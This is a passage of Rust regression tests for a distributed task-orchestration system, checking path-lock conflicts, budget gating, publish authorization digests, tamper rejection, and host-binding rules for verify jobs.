fn astra_r2_p0_4_shared_path_conflict_gate_blocks_build_candidate_while_other_task_running() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    // r2 can verify, initially WITHOUT history_access so NodeVerify runs on r2 while BuildCandidate stays Queued!
    h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "h2".into(),
        binding_gen: 1,
        is_mac: false,
        can_verify: true,
        history_access: false,
    }));
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);

    // Submit Task A on src/p6.rs, run on r1, pass NodeVerify on r2 -> Task A is Succeeded and its
    // BuildCandidate is Queued (waiting for a verifier with history_access).
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-4-a".into(),
        spec: Box::new(standalone_spec("t-p4-a", "src/p6.rs", 20, false)),
    });
    let aa = h.start_active_attempt("t-p4-a");
    let exec_a = h.state.attempts[&aa.attempt].runner.clone();
    // Ensure Task A ran on r1 so r2 is independent verifier
    assert_eq!(exec_a, "r1");
    h.complete_and_stop(&aa, "man-a", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-p4-a"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-p4-a"))
        .unwrap()
        .assignment_id
        .clone();
    assert_eq!(h.state.unified.jobs[&bj].state, JobState::Queued);

    // Submit Task B on the SAME overlapping path `src/p6.rs` -> Task B gets leased & starts Running!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-4-b".into(),
        spec: Box::new(standalone_spec("t-p4-b", "src/p6.rs", 20, false)),
    });
    let ab = h.start_active_attempt("t-p4-b");
    assert_eq!(h.state.tasks["t-p4-b"].state, TaskState::Running);

    // Now grant r2 `history_access: true` (gen 2) and send heartbeat!
    // Task A's queued BuildCandidate MUST NOT be assigned while Task B is Running on `src/p6.rs`!
    h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "h2".into(),
        is_mac: false,
        can_verify: true,
        history_access: true,
        binding_gen: 2,
    }));
    h.heartbeat("r2", &[], 4);
    assert_eq!(
        h.state.unified.jobs[&bj].state,
        JobState::Queued,
        "BuildCandidate MUST NOT be assigned while Task B is Running on overlapping path src/p6.rs"
    );

    // Once Task B finishes & verifies cleanly, Task A's BuildCandidate IS assigned!
    h.complete_and_stop(&ab, "man-b", 2);
    let vj_b = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-p4-b"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj_b, None);
    assert_eq!(h.state.unified.jobs[&bj].state, JobState::Assigned);
}

#[test]
fn astra_r2_p0_5_parent_job_cost_unknown_blocks_graph_jobs_approval_publish_and_retains_path_locks() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
        dev("r3", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2", "r3"]);
    pol.verify_job_budget_units = 5;
    h.configure_policy_and_repo(pol, "r3");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.bind_host("r3", "h3", false, true);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);
    h.heartbeat("r3", &[], 4);

    // 2-node graph a -> b, budget = 60 (room for node tasks + verify jobs)
    let p = plan(
        vec![
            node_spec("a", &[], &["src/a.rs"], "cargo-test", 20, &[]),
            node_spec("b", &["a"], &["src/b.rs"], "cargo-test", 20, &[]),
        ],
        60,
        "cargo-test",
    );
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r2-5".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let ta = h.state.unified.nodes_of("g-r2-5", 1)["a"].task.clone().unwrap();
    let aa = h.start_active_attempt(&ta);
    h.complete_and_stop(&aa, "man-a", 2);

    // NodeVerify for `a` is assigned with a 5-unit job allowance under g-r2-5's parent budget.
    let vj1 = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta))
        .unwrap()
        .clone();
    assert_eq!(vj1.state, JobState::Assigned);
    let parent_budget = h.state.unified.graphs["g-r2-5"].parent_budget.clone();

    // Job expires -> StopPending -> verifier releases Stopped with NO receipt -> job allowance
    // enters CostUnknown (even though task `ta` itself has NO CostUnknown attempt)!
    h.advance_ms(h.state.ws().limits.lease_ttl_ms + 1);
    h.apply_input(Input::Tick);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);
    h.heartbeat("r3", &[], 4);
    let d_rel = h.apply_input(Input::Job {
        from: Harness::id(&vj1.verifier_device),
        assignment_id: vj1.assignment_id.clone(),
        job_gen: vj1.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::Stopped },
    });
    assert!(d_rel.refused.is_none());
    assert!(h.state.unified.budget.parent_has_cost_unknown(&parent_budget));
    assert!(h.state.unified.budget.holder_cost_unknown(&vj1.assignment_id));

    // 1. Re-queued NodeVerify (job_gen == 2) MUST NOT be assigned while parent job allowance is CostUnknown!
    let vj2 = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta) && j.job_gen == 2)
        .unwrap()
        .clone();
    assert_eq!(vj2.state, JobState::Queued);

    // 2. Path lock on `src/a.rs` is RETAINED while parent job allowance is CostUnknown!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-5-other".into(),
        spec: Box::new(standalone_spec("t-other-a", "src/a.rs", 10, false)),
    });
    assert_eq!(h.state.tasks["t-other-a"].state, TaskState::Queued);
    assert_eq!(h.state.tasks["t-other-a"].reason, WaitReason::PathLock.text());

    // 3. Reconcile the CostUnknown job allowance -> NodeVerify assigns cleanly & t-other-a unblocks!
    let d_rc = h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-vj1".into(),
        attempt: vj1.assignment_id.clone(),
        request_id: String::new(),
        units: 2,
    });
    assert!(d_rc.refused.is_none());
    assert!(!h.state.unified.budget.parent_has_cost_unknown(&parent_budget));
    assert_eq!(h.state.unified.jobs[&vj2.assignment_id].state, JobState::Assigned);

    // Finish `a`, let `t-other-a` complete/cancel cleanly so `src/a.rs` is free for BuildCandidate
    h.pass_job(&vj2.assignment_id, None);
    let rev_other = h.state.tasks["t-other-a"].rev;
    h.cmd(
        "op",
        Kind::Cancel(v1::Cancel {
            task: "t-other-a".into(),
            expected_rev: rev_other,
            submit_command: String::new(),
        }),
    );
    if let Some(a_other) = h.state.tasks["t-other-a"].active_attempt.clone() {
        let att = h.state.attempts[&a_other].clone();
        let lref = v1::LeaseRef { task: att.task, attempt: att.id, epoch: att.epoch, fence: att.fence };
        h.msg(
            &att.runner,
            Body::AttemptReport(v1::AttemptReport {
                r#ref: Some(lref),
                evidence: ProcessEvidence::NeverStarted as i32,
            }),
        );
    }
    assert_eq!(h.state.tasks["t-other-a"].state, TaskState::Cancelled);

    // Complete `b` -> BuildCandidate is assigned; report overrun cost_units = 9 > 5!
    let tb = h.state.unified.nodes_of("g-r2-5", 1)["b"].task.clone().unwrap();
    let ab = h.start_active_attempt(&tb);
    h.complete_and_stop(&ab, "man-b", 2);
    let vjb = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&tb))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vjb, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.graph == Some(("g-r2-5".into(), 1)))
        .unwrap()
        .clone();
    // Claim and report BuildCandidate with cost_units = 9 > budget_units (5) -> OVERRUN!
    assert_eq!(bj.state, JobState::Assigned);
    let d_bc_claim = h.apply_input(Input::Job {
        from: Harness::id(&bj.verifier_device),
        assignment_id: bj.assignment_id.clone(),
        job_gen: bj.job_gen,
        message: JobMessage::Claim,
    });
    assert!(d_bc_claim.refused.is_none());
    let cand = Candidate {
        integration_gen: 1,
        candidate_kind: "graph_integration".into(),
        candidate_sha: "sha-g5".into(),
        bundle_sha256: sha256(b"b"),
        diff_object_sha256: sha256(b"d"),
        diff_complete: true,
        test_digest: sha256(b"t"),
        test_log_object_sha256: sha256(b"tl"),
        publish_ref: "refs/heads/wovra/g-r2-5".into(),
    };
    let d_bc_rep = h.apply_input(Input::Job {
        from: Harness::id(&bj.verifier_device),
        assignment_id: bj.assignment_id.clone(),
        job_gen: bj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"rb"),
                log_object_sha256: sha256(b"lb"),
                result_commit: "sha-g5".into(),
                composed_bundle_sha256: [0; 32],
                candidate: Some(cand),
                cost_units: 9,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert!(d_bc_rep.refused.is_none());
    // Overrun locked BuildCandidate allowance -> IntegrateGraph MUST NOT be queued/assigned!
    assert!(h.state.unified.budget.parent_has_cost_unknown(&parent_budget));
    assert!(
        !h.state.unified.jobs.values().any(|j| j.kind == JobKind::IntegrateGraph),
        "IntegrateGraph must be blocked while BuildCandidate allowance has overrun/CostUnknown"
    );
}

#[test]
fn astra_r2_p0_6_publish_rebinds_receipts_and_complete_binding_digest() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);

    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo-test", 20, &[])], 20, "cargo-test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r2-6".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let ta = h.state.unified.nodes_of("g-r2-6", 1)["a"].task.clone().unwrap();
    let aa = h.start_active_attempt(&ta);
    h.complete_and_stop(&aa, "man-6", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.graph == Some(("g-r2-6".into(), 1)))
        .unwrap()
        .assignment_id
        .clone();
    let cand = Candidate {
        integration_gen: 1,
        candidate_kind: "graph_integration".into(),
        candidate_sha: "sha-g6".into(),
        bundle_sha256: sha256(b"b6"),
        diff_object_sha256: sha256(b"d6"),
        diff_complete: true,
        test_digest: sha256(b"t6"),
        test_log_object_sha256: sha256(b"tl6"),
        publish_ref: "refs/heads/wovra/g-r2-6".into(),
    };
    h.pass_job(&bj, Some(cand));
    let ij = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::IntegrateGraph && j.graph == Some(("g-r2-6".into(), 1)))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&ij, None);

    assert_eq!(h.state.unified.graphs["g-r2-6"].status, GraphStatusProto::AwaitingPublishApproval);
    let eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap().clone();
    let ap = h.state.unified.approvals[eff.approval.as_ref().unwrap()].clone();

    // 1. Complete binding_digest MUST depend on candidate_kind, integration_gen, policy_generation, expires_at_ms!
    let base_digest = binding_digest(&eff);
    let mut mod_kind = eff.clone();
    mod_kind.publish.as_mut().unwrap().candidate.candidate_kind = "standalone_task".into();
    assert_ne!(binding_digest(&mod_kind), base_digest);

    let mut mod_igen = eff.clone();
    mod_igen.publish.as_mut().unwrap().candidate.integration_gen = 99;
    assert_ne!(binding_digest(&mod_igen), base_digest);

    let mut mod_pol = eff.clone();
    mod_pol.bound_policy_generation += 1;
    assert_ne!(binding_digest(&mod_pol), base_digest);

    let mut mod_exp = eff.clone();
    mod_exp.bound_expires_at_ms += 1;
    assert_ne!(binding_digest(&mod_exp), base_digest);

    // Approve GitPublish
    let d_ap = h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert!(error_of(&d_ap).is_none());

    // 2. Tampering IntegrateGraph receipt log_object_sha256 MUST fail ConsumeAuthorization rebinding!
    let mut tampered_integ = h.state.clone();
    tampered_integ.unified.jobs.get_mut(&ij).unwrap().receipt.as_mut().unwrap().log_object_sha256 =
        sha256(b"tampered-log");
    let d_t1 =
        tampered_integ.decide(&Input::ConsumeAuthorization { action_id: eff.action_id.clone() }, h.now);
    assert_eq!(d_t1.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // 3. Tampering BuildCandidate diff_object_sha256 MUST fail ConsumeAuthorization rebinding!
    let mut tampered_build = h.state.clone();
    tampered_build
        .unified
        .jobs
        .get_mut(&bj)
        .unwrap()
        .receipt
        .as_mut()
        .unwrap()
        .candidate
        .as_mut()
        .unwrap()
        .diff_object_sha256 = sha256(b"tampered-diff");
    let d_t2 =
        tampered_build.decide(&Input::ConsumeAuthorization { action_id: eff.action_id.clone() }, h.now);
    assert_eq!(d_t2.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // 4. Tampering NodeVerify receipt result_commit to empty MUST fail ConsumeAuthorization rebinding!
    let mut tampered_nv = h.state.clone();
    tampered_nv.unified.jobs.get_mut(&vj).unwrap().receipt.as_mut().unwrap().result_commit.clear();
    let d_t3 = tampered_nv.decide(&Input::ConsumeAuthorization { action_id: eff.action_id.clone() }, h.now);
    assert_eq!(d_t3.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // 5. Untampered state succeeds cleanly!
    let d_ok = h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    assert!(d_ok.refused.is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Sending);
}

#[test]
fn astra_r2_p0_7_generic_probe_v2_rejected_for_git_publish_requires_bound_publish_probe() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-7-sub".into(),
        spec: Box::new(standalone_spec("t-r2-7", "src/p7.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r2-7");
    h.complete_and_stop(&a1, "man-7", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r2-7"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-r2-7"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(
        &bj,
        Some(Candidate {
            integration_gen: 1,
            candidate_kind: "standalone_task".into(),
            candidate_sha: "sha-r2-7".into(),
            bundle_sha256: sha256(b"b7"),
            diff_object_sha256: sha256(b"d7"),
            diff_complete: true,
            test_digest: sha256(b"t7"),
            test_log_object_sha256: sha256(b"tl7"),
            publish_ref: "refs/heads/wovra/t-r2-7".into(),
        }),
    );

    let eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap().clone();
    let ap = h.state.unified.approvals[eff.approval.as_ref().unwrap()].clone();
    h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    let digest = binding_digest(&h.state.unified.effects[&eff.action_id]);

    // Move GitPublish to Unknown via NoResponse from frozen publisher r2
    h.apply_input(Input::PublishReceipt {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        outcome: RemoteOutcome::NoResponse,
    });
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // 1. Generic ProbeV2(Found) MUST be rejected with PermissionDenied, keeping state Unknown!
    let d_gen = h.apply_input(Input::ProbeV2 {
        action_id: eff.action_id.clone(),
        send_gen: 1,
        outcome: ProbeOutcome::Found { receipt: "forged-generic".into() },
    });
    assert_eq!(d_gen.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // 2. PublishProbe from wrong device (r1), wrong ref, wrong sha, or empty receipt MUST all fail!
    let d_wrong_dev = h.apply_input(Input::PublishProbe {
        from: Harness::id("r1"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        publish_ref: "refs/heads/wovra/t-r2-7".into(),
        candidate_sha: "sha-r2-7".into(),
        outcome: ProbeOutcome::Found { receipt: "durable-rcpt".into() },
    });
    assert_eq!(d_wrong_dev.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));

    let d_wrong_ref = h.apply_input(Input::PublishProbe {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        publish_ref: "refs/heads/wovra/wrong".into(),
        candidate_sha: "sha-r2-7".into(),
        outcome: ProbeOutcome::Found { receipt: "durable-rcpt".into() },
    });
    assert_eq!(d_wrong_ref.refused.as_ref().map(|r| r.code), Some(ErrorCode::PermissionDenied));

    let d_empty_rcpt = h.apply_input(Input::PublishProbe {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        publish_ref: "refs/heads/wovra/t-r2-7".into(),
        candidate_sha: "sha-r2-7".into(),
        outcome: ProbeOutcome::Found { receipt: String::new() },
    });
    assert_eq!(d_empty_rcpt.refused.as_ref().map(|r| r.code), Some(ErrorCode::InvalidMessage));
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // 3. Exact bound PublishProbe from frozen publisher r2 settles to Done!
    let d_ok = h.apply_input(Input::PublishProbe {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        publish_ref: "refs/heads/wovra/t-r2-7".into(),
        candidate_sha: "sha-r2-7".into(),
        outcome: ProbeOutcome::Found { receipt: "refs/heads/wovra/t-r2-7@sha-r2-7".into() },
    });
    assert!(d_ok.refused.is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Done);
}

#[test]
fn astra_r2_p0_8_migrated_legacy_input_above_inputs_read_is_uncertain_not_pending() {
    let h = Harness::new(vec![dev("op", &all_roles())]);
    let mut legacy = h.state.clone();
    let t_leg = wovra_core::home::Task {
        id: "t-leg-above".into(),
        session: SESSION.into(),
        state: TaskState::Running,
        rev: 2,
        reason: String::new(),
        creator: "op".into(),
        submit_command: "c0".into(),
        input: String::new(),
        base: "b0".into(),
        needs: vec![],
        pinned_runner: None,
        retry_safe: false,
        reserved: 0,
        fence: 1,
        active_attempt: None,
        last_attempt: None,
        unproven: BTreeSet::new(),
        auto_retries: 0,
        cancel_requested: false,
        pause_requested: false,
        needs_review: false,
        checkpoint: String::new(),
        manifest: String::new(),
        queue_no: 1,
        barrier: 0,
        next_input: 3,
        inputs_read: 0, // Both no=1 and no=2 are ABOVE inputs_read!
    };
    legacy.apply(&wovra_core::home::Change::Task(t_leg));
    for no in [1u64, 2] {
        legacy.apply(&wovra_core::home::Change::Input(wovra_core::home::InputItem {
            task: "t-leg-above".into(),
            no,
            command_id: format!("f{no}"),
            text: format!("legacy-{no}"),
            logical_input_id: format!("li-leg-{no}"),
            tracked_by_ledger: false,
        }));
    }

    // BOTH migrated legacy inputs MUST be Uncertain (NEVER Pending, even with no > inputs_read)!
    let led = legacy.input_ledger("t-leg-above");
    assert_eq!(led.len(), 2);
    for entry in &led {
        assert_eq!(entry.state, InputDeliveryState::Uncertain);
        assert_eq!(entry.delivery_no, 0);
        assert!(entry.attempt.is_none());
    }

    // Both resolve cleanly via delivery-0 ResolveUncertainInput without an Attempt record!
    let d1 = legacy.decide(
        &Input::ResolveUncertainInput {
            from: Harness::id("op"),
            command_id: "res-1".into(),
            resolution: ResolveUncertainInput {
                task: "t-leg-above".into(),
                logical_input_id: "li-leg-1".into(),
                expected_delivery_no: 0,
                choice: InputResolution::MarkConfirmedApplied,
            },
        },
        h.now,
    );
    assert!(d1.refused.is_none(), "{d1:?}");
    apply(&mut legacy, &d1);
    let d2 = legacy.decide(
        &Input::ResolveUncertainInput {
            from: Harness::id("op"),
            command_id: "res-2".into(),
            resolution: ResolveUncertainInput {
                task: "t-leg-above".into(),
                logical_input_id: "li-leg-2".into(),
                expected_delivery_no: 0,
                choice: InputResolution::MarkUserSkipped,
            },
        },
        h.now,
    );
    assert!(d2.refused.is_none(), "{d2:?}");
    apply(&mut legacy, &d2);
    let led_after = legacy.input_ledger("t-leg-above");
    assert_eq!(led_after[0].state, InputDeliveryState::Applied);
    assert_eq!(led_after[1].state, InputDeliveryState::UserSkipped);
}

#[test]
fn astra_r2_p0_9_missing_frozen_host_id_not_reconstructed_from_current_binding() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.allow_single_host_self_verify = true;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "host-1", true, true);
    h.bind_host("r2", "host-2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-9-sub".into(),
        spec: Box::new(standalone_spec("t-r2-9", "src/h9b.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r2-9");

    // Simulate legacy attempt lacking frozen `(host_id, host_binding_gen)` WHILE r1 STILL has a
    // current valid HostBinding("host-1")!
    let att = h.state.attempts.get_mut(&a1.attempt).unwrap();
    att.host_id.clear();
    att.host_binding_gen = 0;

    h.complete_and_stop(&a1, "man-9b", 2);

    // NodeVerify MUST contain "" sentinel (NEVER reconstructed from current r1 -> host-1 binding!)
    // and MUST remain Queued (neither r2 nor self-verify may run)!
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r2-9"))
        .unwrap();
    assert!(vj.upstream_hosts.contains(""));
    assert!(!vj.upstream_hosts.contains("host-1"));
    assert_eq!(vj.state, JobState::Queued);
    assert_eq!(h.state.tasks["t-r2-9"].reason, GraphWait::NoIndependentVerifierAvailable.text());
}

#[test]
fn astra_r2_p1_10_hard_command_duration_cap_on_initial_ttl_renew_and_dispatch() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.lead_bounds.max_duration_ms = 500;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);

    let t0 = h.now.mono_ms;
    let d_start = h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "r2-10-lead".into(),
        turn: Box::new(LeadTurn {
            task: "t-r2-10".into(),
            turn_id: "turn-10".into(),
            session: SESSION.into(),
            buddy_id: "buddy-10".into(),
            replan: false,
            input: "plan".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 30,
            turn_units: 10,
        }),
    });
    assert!(d_start.refused.is_none());

    // 1. Initial lease TTL MUST be strictly capped at 500 ms (NOT 30_000 ms)!
    let lease_offer = d_start
        .send
        .iter()
        .find_map(|(_, b)| match b {
            Body::Lease(l) => Some(l.clone()),
            _ => None,
        })
        .expect("lease offer");
    assert_eq!(lease_offer.ttl_ms, 500);
    let lref = lease_offer.r#ref.clone().unwrap();
    let runner = lease_offer.runner.clone();
    assert_eq!(h.state.attempts[&lref.attempt].expires_at, t0 + 500);

    // 2. Claim & Start at t0 + 200 -> ttl_ms capped at remaining 300 ms!
    h.advance_ms(200);
    let d_claim = h.msg(&runner, Body::Claimed(v1::Claimed { r#ref: Some(lref.clone()), echo: 1 }));
    let claim_ttl = d_claim
        .send
        .iter()
        .find_map(|(_, b)| match b {
            Body::LeaseAck(a) => Some(a.ttl_ms),
            _ => None,
        })
        .unwrap();
    assert_eq!(claim_ttl, 300);
    h.msg(&runner, Body::Started(v1::Started { r#ref: Some(lref.clone()), echo: 2 }));
    assert_eq!(h.state.attempts[&lref.attempt].expires_at, t0 + 500);

    // 3. Renew at t0 + 350 -> ttl_ms capped at remaining 150 ms!
    h.advance_ms(150);
    let d_ren_ok = h.msg(&runner, Body::Renew(v1::Renew { r#ref: Some(lref.clone()), echo: 3 }));
    let ren_ttl = d_ren_ok
        .send
        .iter()
        .find_map(|(_, b)| match b {
            Body::LeaseAck(a) => Some(a.ttl_ms),
            _ => None,
        })
        .unwrap();
    assert_eq!(ren_ttl, 150);

    // 4. Advance to t0 + 501 (past 500 ms command deadline) and send Renew:
    //    MUST refuse with BudgetExceeded AND emit StopOrder!
    h.advance_ms(151);
    let d_ren_late = h.msg(&runner, Body::Renew(v1::Renew { r#ref: Some(lref.clone()), echo: 4 }));
    assert_eq!(error_of(&d_ren_late), Some(ErrorCode::BudgetExceeded));
    assert!(
        d_ren_late.send.iter().any(|(_, b)| matches!(b, Body::StopOrder(_))),
        "late Renew past command deadline must emit StopOrder: {d_ren_late:?}"
    );

    // 5. After Tick + cost settlement + Stopped proof, downstream dispatch/restart MUST remain refused!
    h.apply_input(Input::Tick);
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-10".into(),
        attempt: lref.attempt.clone(),
        request_id: String::new(),
        units: 1,
    });
    h.report_stopped(&lref);
    let rev = h.state.tasks["t-r2-10"].rev;
    h.cmd(
        "op",
        Kind::ResolveTask(v1::ResolveTask {
            task: "t-r2-10".into(),
            expected_rev: rev,
            resolution: v1::Resolution::Retry as i32,
        }),
    );
    h.heartbeat("r1", &[], 2);
    assert_eq!(
        h.state.tasks["t-r2-10"].state,
        TaskState::Queued,
        "expired command must NOT be re-dispatched past command duration cap"
    );
}

// ============================================================================
// 9. Astra Round-3 Compliance Regression Tests (5 P0 + 1 P1)
// ============================================================================

#[test]
fn astra_r3_p0_3_fail_closed_capability_evidence_and_strict_mac_only_platform() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
        dev("r3", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2", "r3"]);
    pol.verify_templates.insert(
        "xcode-check".into(),
        VerifyTemplate {
            id: "xcode-check".into(),
            command: "xcodebuild test".into(),
            required_needs: BTreeSet::from(["xcode".into()]),
            requires_history_access: false,
            mac_only: true,
        },
    );
    h.configure_policy_and_repo(pol, "r3");
    // r1 and r2 are NON-Mac hosts that falsely/incidentally advertise `"xcode"` capability!
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &["xcode"], 2);
    h.heartbeat("r2", &["xcode"], 2);

    // 1. Precheck MUST reject non-Mac hosts for `mac_only` template even when they advertise `"xcode"`!
    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "xcode-check", 20, &[])], 20, "xcode-check");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r3-mac".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    assert_eq!(h.state.unified.graphs["g-r3-mac"].status, GraphStatusProto::Paused);
    assert_eq!(h.state.unified.graphs["g-r3-mac"].wait, Some(GraphWait::NoIndependentVerifierAvailable));

    // 2. Standalone NodeVerify with `mac_only` template MUST stay Queued while only non-Mac r1/r2 are online!
    let mut spec = standalone_spec("t-r3-mac", "src/mac.rs", 20, false);
    spec.verify_cmd = "xcode-check".into();
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-mac-sub".into(),
        spec: Box::new(spec),
    });
    let a1 = h.start_active_attempt("t-r3-mac");
